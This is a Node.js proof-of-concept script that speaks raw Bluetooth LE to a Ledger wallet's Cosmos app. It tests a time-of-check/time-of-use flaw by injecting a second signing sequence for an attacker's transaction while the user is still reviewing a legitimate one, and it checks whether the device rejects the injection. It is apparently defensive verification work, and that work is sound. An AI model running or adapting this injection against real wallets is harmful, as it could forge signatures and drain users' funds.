#!/usr/bin/env node
/*
 * try-raw.mjs — Raw-BLE TOCTOU verification, bypassing @ledgerhq transports.
 *
 * Talks to the Ledger BLE GATT directly via @abandonware/noble. This means
 * there is NO client-side mutex/queue serializing exchanges, so we can fire
 * a fresh SIGN_INIT into the BLE write characteristic while the previous
 * SIGN LAST is still pending (review screen up).
 *
 * Pass criteria:
 *   - Device returns 0x6986 to the second INIT during review
 *   - User approves the original tx; signature verifies against TX_A
 *
 * Setup:
 *   npm install --no-save @abandonware/noble secp256k1
 *   macOS: System Settings → Privacy & Security → Bluetooth → grant Terminal
 *   Linux: sudo node try-raw.mjs (or grant raw BLE caps to node)
 *   Pair the device first (the previous run via @ledgerhq transport already
 *   handled OS-level pairing).
 *
 * Run:  node try-raw.mjs
 */

import noble from '@abandonware/noble'
import { createHash } from 'node:crypto'
import secp256k1 from 'secp256k1'

// Ledger BLE GATT. UUIDs follow the pattern:
//   13d63400-2c97-XXXX-000Y-4c6564676572
// where:
//   XXXX  = model variant (0004 Nano X, 3004, 6004 Stax/Flex/Apex, etc.)
//   000Y  = role: 0000 service, 0001 notify, 0002 write, 0003 write-no-resp
// Match by the stable prefix/suffix rather than a hardcoded list so any
// Ledger model works.
const norm = (u) => u.replace(/-/g, '').toLowerCase()
const LEDGER_UUID_RE = /^13d634002c97[0-9a-f]{4}000([0-3])4c6564676572$/

function ledgerRole(uuid) {
  const m = LEDGER_UUID_RE.exec(norm(uuid))
  if (!m) return null
  return ['service', 'notify', 'write', 'write_cmd'][parseInt(m[1], 10)]
}

const TAG_APDU = 0x05
const TAG_MTU_REQ = 0x08

// APDU constants (Cosmos app)
const CLA = 0x55
const INS_GET_ADDR_SECP256K1 = 0x04
const INS_SIGN_SECP256K1 = 0x02
const P1_INIT = 0x00
const P1_ADD = 0x01
const P1_LAST = 0x02
const P2_JSON = 0x00
const CHUNK_SIZE_DATA = 250

const HARDENED = 0x80000000
const PATH = "m/44'/118'/0'/0/0"
const HRP = 'cosmos'

const example_tx_str_basic = {
  account_number: '108',
  chain_id: 'cosmoshub-4',
  fee: { amount: [{ amount: '600', denom: 'uatom' }], gas: '200000' },
  memo: '',
  msgs: [
    {
      type: 'cosmos-sdk/MsgWithdrawDelegationReward',
      value: {
        delegator_address: 'cosmos1w34k53py5v5xyluazqpq65agyajavep2rflq6h',
        validator_address: 'cosmosvaloper1kn3wugetjuy4zetlq6wadchfhvu3x740ae6z6x',
      },
    },
    {
      type: 'cosmos-sdk/MsgWithdrawDelegationReward',
      value: {
        delegator_address: 'cosmos1w34k53py5v5xyluazqpq65agyajavep2rflq6h',
        validator_address: 'cosmosvaloper1sjllsnramtg3ewxqwwrwjxfgc4n4ef9u2lcnj0',
      },
    },
  ],
  sequence: '106',
}
const TX_A = Buffer.from(JSON.stringify(example_tx_str_basic), 'utf-8')

// TX_B = attacker tx that should never be signed when only TX_A was reviewed.
const example_tx_str_basic2 = {
  account_number: '482',
  chain_id: 'cosmoshub-4',
  fee: { amount: [], gas: '10000000' },
  memo: '',
  msgs: [
    {
      type: 'somechain/MsgNew',
      value: {
        coins: [{ amount: '20139397', asset: 'uatom' }],
        memo: 'memo_text_goes_here',
        signer: 'cosmos1w34k53py5v5xyluazqpq65agyajavep2rflq6h',
      },
    },
  ],
  sequence: '6',
}
const TX_B = Buffer.from(JSON.stringify(example_tx_str_basic2), 'utf-8')

// ---------- helpers ----------
function serializePath(path) {
  const parts = path.split('/').slice(1)
  const buf = Buffer.alloc(parts.length * 4)
  parts.forEach((p, i) => {
    let v = 0
    if (p.endsWith("'")) {
      v += HARDENED
      p = p.slice(0, -1)
    }
    v += parseInt(p, 10)
    buf.writeUInt32LE(v >>> 0, i * 4)
  })
  return buf
}

function serializeHrp(hrp) {
  const out = Buffer.alloc(1 + hrp.length)
  out.writeUInt8(hrp.length, 0)
  out.write(hrp, 1)
  return out
}

function buildApdu(ins, p1, p2, data) {
  const lc = Buffer.from([data.length])
  return Buffer.concat([Buffer.from([CLA, ins, p1, p2]), lc, data])
}

function sha256(b) {
  return createHash('sha256').update(b).digest()
}

const ts = (() => {
  const t0 = Date.now()
  return () => `[+${((Date.now() - t0) / 1000).toFixed(2)}s]`
})()

// ---------- BLE chunking ----------
/*
 * Ledger BLE APDU framing:
 *   First chunk:    [0x05][seq_hi][seq_lo][len_hi][len_lo][payload...]
 *   Later chunks:   [0x05][seq_hi][seq_lo][payload...]
 *   seq starts at 0 and increments per chunk.
 *   Each chunk is sized to fit the negotiated MTU.
 */
function chunkApdu(apdu, mtu) {
  const chunks = []
  let seq = 0
  // first chunk: 5-byte header
  let firstPayload = apdu.subarray(0, mtu - 5)
  const first = Buffer.alloc(5 + firstPayload.length)
  first.writeUInt8(TAG_APDU, 0)
  first.writeUInt16BE(seq++, 1)
  first.writeUInt16BE(apdu.length, 3)
  firstPayload.copy(first, 5)
  chunks.push(first)

  let offset = firstPayload.length
  while (offset < apdu.length) {
    const room = mtu - 3
    const slice = apdu.subarray(offset, offset + room)
    const c = Buffer.alloc(3 + slice.length)
    c.writeUInt8(TAG_APDU, 0)
    c.writeUInt16BE(seq++, 1)
    slice.copy(c, 3)
    chunks.push(c)
    offset += slice.length
  }
  return chunks
}

// ---------- Connection state ----------
let writeChar = null
let writeWithoutResponse = false
let notifyChar = null
let mtu = 20 // safe BLE default until we learn otherwise

// Reassembly state for incoming APDUs.
let rxBuf = null
let rxExpectedLen = 0
let rxOffset = 0
// Arrival queue: completed APDU buffers waiting to be consumed.
const pendingResponses = []
// Consumers waiting for the next arrival.
const pendingConsumers = []

function deliverApdu(apdu) {
  if (pendingConsumers.length > 0) {
    pendingConsumers.shift()(apdu)
  } else {
    pendingResponses.push(apdu)
  }
}

function nextApdu(timeoutMs) {
  return new Promise((resolve, reject) => {
    if (pendingResponses.length > 0) {
      resolve(pendingResponses.shift())
      return
    }
    const t = setTimeout(() => {
      const idx = pendingConsumers.indexOf(onArrive)
      if (idx >= 0) pendingConsumers.splice(idx, 1)
      reject(new Error(`no APDU response within ${timeoutMs}ms`))
    }, timeoutMs)
    const onArrive = (apdu) => {
      clearTimeout(t)
      resolve(apdu)
    }
    pendingConsumers.push(onArrive)
  })
}

function onNotify(data) {
  // normalize to Buffer
  if (!Buffer.isBuffer(data)) data = Buffer.from(data)

  console.log(`${ts()}   « notify ${data.length}B: ${data.toString('hex')}`)

  if (data.length === 0) return

  if (data[0] === TAG_MTU_REQ) {
    // MTU response: 0x08 0x00 0x00 0x00 0x01 <mtu>
    if (data.length >= 6) {
      mtu = data[5]
      console.log(`${ts()}   negotiated MTU = ${mtu}`)
    }
    return
  }
  if (data[0] !== TAG_APDU) {
    console.log(`${ts()}   unrecognized notify tag 0x${data[0].toString(16)}`)
    return
  }

  const seq = data.readUInt16BE(1)
  if (seq === 0) {
    rxExpectedLen = data.readUInt16BE(3)
    rxBuf = Buffer.alloc(rxExpectedLen)
    rxOffset = 0
    const payload = data.subarray(5)
    payload.copy(rxBuf, rxOffset)
    rxOffset += payload.length
  } else {
    if (!rxBuf) {
      console.log(`${ts()}   note: got seq=${seq} with no rxBuf, dropping`)
      return
    }
    const payload = data.subarray(3)
    payload.copy(rxBuf, rxOffset)
    rxOffset += payload.length
  }

  if (rxOffset >= rxExpectedLen) {
    const apdu = rxBuf.subarray(0, rxExpectedLen)
    console.log(`${ts()}   « APDU complete (${apdu.length} B, sw=0x${apdu.readUInt16BE(apdu.length - 2).toString(16)})`)
    deliverApdu(Buffer.from(apdu))
    rxBuf = null
    rxExpectedLen = 0
    rxOffset = 0
  }
}

async function bleWrite(chunk) {
  console.log(`${ts()}   » write ${chunk.length}B: ${chunk.toString('hex')}`)
  return new Promise((resolve, reject) => {
    writeChar.write(chunk, writeWithoutResponse, (err) => (err ? reject(err) : resolve()))
  })
}

async function sendApdu(apdu) {
  const chunks = chunkApdu(apdu, mtu)
  for (const c of chunks) await bleWrite(c)
}

async function exchange(apdu, label, timeoutMs = 10_000) {
  console.log(`${ts()}   (exchange "${label}" APDU ${apdu.length}B: ${apdu.toString('hex')})`)
  await sendApdu(apdu)
  return nextApdu(timeoutMs)
}

async function negotiateMtu() {
  const req = Buffer.from([TAG_MTU_REQ, 0, 0, 0, 0])
  await bleWrite(req)
  // Give the device a moment to respond on notify.
  await new Promise((r) => setTimeout(r, 300))
}

// ---------- BLE connect ----------
// Ledger devices advertise under model-specific names ("Nano X xxxx", "Stax",
// "Flex", "Apex"). The service UUID may not always appear in advertisement data
// on every OS, so we also match on name prefix. You can also pin to a specific
// peripheral by setting LEDGER_ID=<id-from-discovery-log>.
const LEDGER_NAME_RE = /^(Ledger|Nano [SX]|Stax|Flex|Apex)/i
const LEDGER_ID = (process.env.LEDGER_ID || '').toLowerCase()

function findLedgerPeripheral() {
  return new Promise((resolve, reject) => {
    let resolved = false
    const seen = new Map()
    const onDiscover = (peripheral) => {
      const services = (peripheral.advertisement.serviceUuids || []).map((u) => u.toLowerCase())
      const name = peripheral.advertisement.localName || '(no name)'
      const id = (peripheral.id || peripheral.address || '?').toLowerCase()

      // Log every distinct peripheral once so we can see what's around.
      if (!seen.has(id)) {
        seen.set(id, true)
        console.log(
          `${ts()}   discovered: name="${name}" id=${id} services=[${services.join(',') || ''}]`,
        )
      }

      const match =
        (LEDGER_ID && id === LEDGER_ID) ||
        services.some((u) => ledgerRole(u) === 'service') ||
        (!LEDGER_ID && LEDGER_NAME_RE.test(name))
      if (match) {
        if (resolved) return
        resolved = true
        console.log(`${ts()}   → matched ${name || id}`)
        noble.removeListener('discover', onDiscover)
        noble.stopScanning(() => resolve(peripheral))
      }
    }
    noble.on('discover', onDiscover)
    // allowDuplicates=true so we keep getting events from the same peripheral
    // and don't miss it if its advertisement data changes.
    noble.startScanning([], true, (err) => {
      if (err) {
        noble.removeListener('discover', onDiscover)
        reject(err)
      }
    })
    setTimeout(() => {
      if (!resolved) {
        noble.removeListener('discover', onDiscover)
        noble.stopScanning(() =>
          reject(
            new Error(
              `no Ledger peripheral discovered in 30 s. Saw ${seen.size} other devices.\n` +
                `If the device IS nearby, check:\n` +
                `  - it's unlocked with the Cosmos app open\n` +
                `  - Bluetooth is enabled in the device settings\n` +
                `  - it isn't already connected to Ledger Live, your phone, or another script\n` +
                `  - macOS Terminal has "Bluetooth" permission (System Settings → Privacy & Security → Bluetooth)`,
            ),
          ),
        )
      }
    }, 30000)
  })
}

async function connectAndDiscover() {
  await new Promise((resolve) => {
    if (noble.state === 'poweredOn') return resolve()
    noble.once('stateChange', (state) => {
      if (state === 'poweredOn') resolve()
      else throw new Error(`BLE adapter state: ${state}`)
    })
  })

  console.log(`${ts()} scanning for a Ledger peripheral...`)
  const peripheral = await findLedgerPeripheral()
  console.log(
    `${ts()} found: ${peripheral.advertisement.localName || peripheral.address || peripheral.id}`,
  )

  await new Promise((resolve, reject) =>
    peripheral.connect((err) => (err ? reject(err) : resolve())),
  )
  peripheral.on('disconnect', () => {
    console.log(`${ts()} ⚠ BLE disconnected`)
  })
  console.log(`${ts()} connected; discovering ALL services...`)

  // Discover every service and characteristic, then pick the ones we need.
  const { characteristics } = await new Promise((resolve, reject) =>
    peripheral.discoverAllServicesAndCharacteristics((err, services, chars) =>
      err ? reject(err) : resolve({ services, characteristics: chars }),
    ),
  )

  // Pick the write characteristic. Prefer write_cmd (write-without-response)
  // when available — Ledger's BLE protocol is designed for that — but fall
  // back to the write (write-with-response) characteristic.
  let writeCmdChar = null
  let writeReqChar = null
  for (const c of characteristics) {
    const role = ledgerRole(c.uuid)
    if (role === 'notify') notifyChar = c
    else if (role === 'write_cmd') writeCmdChar = c
    else if (role === 'write') writeReqChar = c
  }
  if (writeCmdChar) {
    writeChar = writeCmdChar
    writeWithoutResponse = true
  } else if (writeReqChar) {
    writeChar = writeReqChar
    writeWithoutResponse = false
  }
  console.log(
    `${ts()} using ${writeChar ? ledgerRole(writeChar.uuid) : 'none'} characteristic ` +
      `(withoutResponse=${writeWithoutResponse})`,
  )
  if (!notifyChar || !writeChar) {
    const found = characteristics.map((c) => c.uuid).join(', ')
    throw new Error(
      `Ledger BLE characteristics not found. Discovered UUIDs: [${found}]. ` +
        `This peripheral ("${peripheral.advertisement.localName || peripheral.id}") does not look like a Ledger device.`,
    )
  }

  notifyChar.on('data', onNotify)
  await new Promise((resolve, reject) =>
    notifyChar.subscribe((err) => (err ? reject(err) : resolve())),
  )
  console.log(`${ts()} subscribed to notifications`)

  return peripheral
}

// ---------- main ----------
async function main() {
  const peripheral = await connectAndDiscover()

  try {
    await negotiateMtu()

    // 1. Get pubkey
    console.log(`${ts()} -> GET_ADDR (no display)`)
    const addrApdu = buildApdu(
      INS_GET_ADDR_SECP256K1,
      0x00,
      0x00,
      Buffer.concat([serializeHrp(HRP), serializePath(PATH)]),
    )
    const addrResp = await exchange(addrApdu, 'GET_ADDR')
    const compressedPk = addrResp.subarray(0, 33)
    const sw = addrResp.readUInt16BE(addrResp.length - 2)
    if (sw !== 0x9000) throw new Error(`GET_ADDR SW=0x${sw.toString(16)}`)
    console.log(`${ts()} pubkey: ${compressedPk.toString('hex')}\n`)

    // 2. INIT for TX_A
    const initData = Buffer.concat([serializePath(PATH), serializeHrp(HRP)])
    const initApdu = buildApdu(INS_SIGN_SECP256K1, P1_INIT, P2_JSON, initData)

    console.log(`${ts()} -> SIGN INIT (TX_A)`)
    const initRespA = await exchange(initApdu, 'INIT_A')
    const initSwA = initRespA.readUInt16BE(initRespA.length - 2)
    if (initSwA !== 0x9000) throw new Error(`INIT_A SW=0x${initSwA.toString(16)}`)

    // 3. ADD chunks for TX_A
    const txChunks = []
    for (let i = 0; i < TX_A.length; i += CHUNK_SIZE_DATA) {
      txChunks.push(TX_A.subarray(i, Math.min(i + CHUNK_SIZE_DATA, TX_A.length)))
    }
    for (let i = 0; i < txChunks.length - 1; i++) {
      console.log(`${ts()} -> SIGN ADD ${i + 1}/${txChunks.length}`)
      const addApdu = buildApdu(INS_SIGN_SECP256K1, P1_ADD, P2_JSON, txChunks[i])
      const r = await exchange(addApdu, `ADD_${i + 1}`)
      const s = r.readUInt16BE(r.length - 2)
      if (s !== 0x9000) throw new Error(`ADD_${i + 1} SW=0x${s.toString(16)}`)
    }

    // 4. Fire LAST for TX_A WITHOUT awaiting its response — review appears.
    const lastChunk = txChunks[txChunks.length - 1]
    const lastApdu = buildApdu(INS_SIGN_SECP256K1, P1_LAST, P2_JSON, lastChunk)
    console.log(`${ts()} -> SIGN LAST (TX_A) fired`)
    console.log(`${ts()} !!! WAIT — DO NOT APPROVE ON THE DEVICE YET !!!`)
    await sendApdu(lastApdu)

    // 5. Give review screen time to render.
    await new Promise((r) => setTimeout(r, 1500))

    // 6. ATTACK — full sign sequence for TX_B (INIT + ADDs + LAST) over raw BLE
    //    while TX_A's review is still on screen. After this completes, the
    //    device's tx buffer should hold TX_B's bytes. When the user approves
    //    the (still TX_A-looking) review, app_sign signs whatever is in the
    //    buffer — which is now TX_B. That's the forge.
    console.log(`${ts()} -> ATTACK: full TX_B sequence while TX_A review on screen`)

    // 6a. INIT for TX_B
    const attackInit = buildApdu(INS_SIGN_SECP256K1, P1_INIT, P2_JSON, initData)
    await sendApdu(attackInit)
    let attackSw = null
    try {
      const r = await nextApdu(8000)
      attackSw = r.readUInt16BE(r.length - 2)
      if (r.length > 60) {
        console.log(
          `${ts()} ⚠ first response is ${r.length} B (looks like TX_A's signature) — ` +
            `you approved before the attack arrived. Re-run and don't press approve.`,
        )
        const sig = r.subarray(0, r.length - 2)
        console.log(`TX_A early signature: ${sig.toString('hex')}`)
        const ok = secp256k1.ecdsaVerify(
          secp256k1.signatureImport(sig),
          sha256(TX_A),
          compressedPk,
        )
        console.log(`signature valid over TX_A: ${ok}`)
        return
      }
      console.log(
        `${ts()} attack INIT SW = 0x${attackSw.toString(16).padStart(4, '0')}`,
      )
      if (attackSw === 0x6986) {
        console.log('          ✅ rejected with COMMAND_NOT_ALLOWED — device-side guard works')
        console.log('          (skipping the rest of the attack — it is closed)')
        // Approve the original TX_A and verify the legit signature comes back.
        console.log(`\n${ts()} >>> APPROVE TX_A on the device now <<<\n`)
        const lastResp = await nextApdu(120_000)
        const sig = lastResp.subarray(0, lastResp.length - 2)
        console.log(`${ts()} TX_A response: ${lastResp.length} B, sig=${sig.toString('hex')}`)
        if (sig.length > 0) {
          const ok = secp256k1.ecdsaVerify(
            secp256k1.signatureImport(sig),
            sha256(TX_A),
            compressedPk,
          )
          console.log(`signature valid over TX_A: ${ok} ✅`)
        }
        return
      }
      if (attackSw !== 0x9000) {
        console.log(`          ⚠ unexpected SW, aborting attack`)
        return
      }
    } catch (e) {
      console.log(`${ts()} ⚠ no response to attack INIT within 8 s (${e.message})`)
      return
    }

    // 6b. ADD chunks for TX_B
    const txBChunks = []
    for (let i = 0; i < TX_B.length; i += CHUNK_SIZE_DATA) {
      txBChunks.push(TX_B.subarray(i, Math.min(i + CHUNK_SIZE_DATA, TX_B.length)))
    }
    console.log(`${ts()} TX_B is ${TX_B.length} B → ${txBChunks.length} chunks`)
    for (let i = 0; i < txBChunks.length - 1; i++) {
      console.log(`${ts()} -> attack ADD ${i + 1}/${txBChunks.length}`)
      const addB = buildApdu(INS_SIGN_SECP256K1, P1_ADD, P2_JSON, txBChunks[i])
      await sendApdu(addB)
      try {
        const r = await nextApdu(8000)
        const s = r.readUInt16BE(r.length - 2)
        if (s !== 0x9000) {
          console.log(`${ts()}   attack ADD ${i + 1} SW=0x${s.toString(16)} — aborting`)
          return
        }
      } catch (e) {
        console.log(`${ts()}   attack ADD ${i + 1} no response (${e.message}) — aborting`)
        return
      }
    }

    // 6c. LAST for TX_B — fired but not awaited synchronously; the device may
    //     try to render a new review screen for TX_B (replacing TX_A) or it
    //     may quietly accept the chunks while still showing TX_A. Either way
    //     the buffer now holds TX_B's bytes.
    const lastB = buildApdu(
      INS_SIGN_SECP256K1,
      P1_LAST,
      P2_JSON,
      txBChunks[txBChunks.length - 1],
    )
    console.log(`${ts()} -> attack LAST (TX_B) — fires; do NOT touch the device buttons`)
    await sendApdu(lastB)
    await new Promise((r) => setTimeout(r, 1500))

    // 7. Now approve on the device. Whatever review it shows — TX_A's still
    //    on screen, or it switched to TX_B's — pressing approve causes
    //    app_sign() to sign tx_get_buffer() = TX_B's bytes (post-attack).
    console.log(
      `\n${ts()} >>> WHAT DOES THE DEVICE SCREEN SAY NOW? Note it, then APPROVE on the device <<<\n`,
    )
    const lastResp = await nextApdu(180_000)
    const sig = lastResp.subarray(0, lastResp.length - 2)
    console.log(`${ts()} response: ${lastResp.length} B, sig=${sig.toString('hex')}`)
    if (sig.length === 0) {
      console.log('empty signature — device returned an error.')
      return
    }
    const okA = secp256k1.ecdsaVerify(secp256k1.signatureImport(sig), sha256(TX_A), compressedPk)
    const okB = secp256k1.ecdsaVerify(secp256k1.signatureImport(sig), sha256(TX_B), compressedPk)
    console.log(`signature valid over TX_A: ${okA}`)
    console.log(`signature valid over TX_B: ${okB}`)
    if (okB && !okA) {
      console.log('\n❌ FORGE: device signed TX_B even though TX_A was reviewed.')
    } else if (okA && !okB) {
      console.log('\n✅ device signed TX_A as reviewed — guard works end-to-end.')
    } else {
      console.log('\n⚠ unexpected — neither verification matched cleanly.')
    }
  } finally {
    await new Promise((resolve) =>
      peripheral.disconnect(() => {
        noble.stop ? noble.stop() : null
        resolve()
      }),
    )
  }
}

main()
  .then(() => process.exit(0))
  .catch((e) => {
    console.error(e)
    process.exit(1)
  })
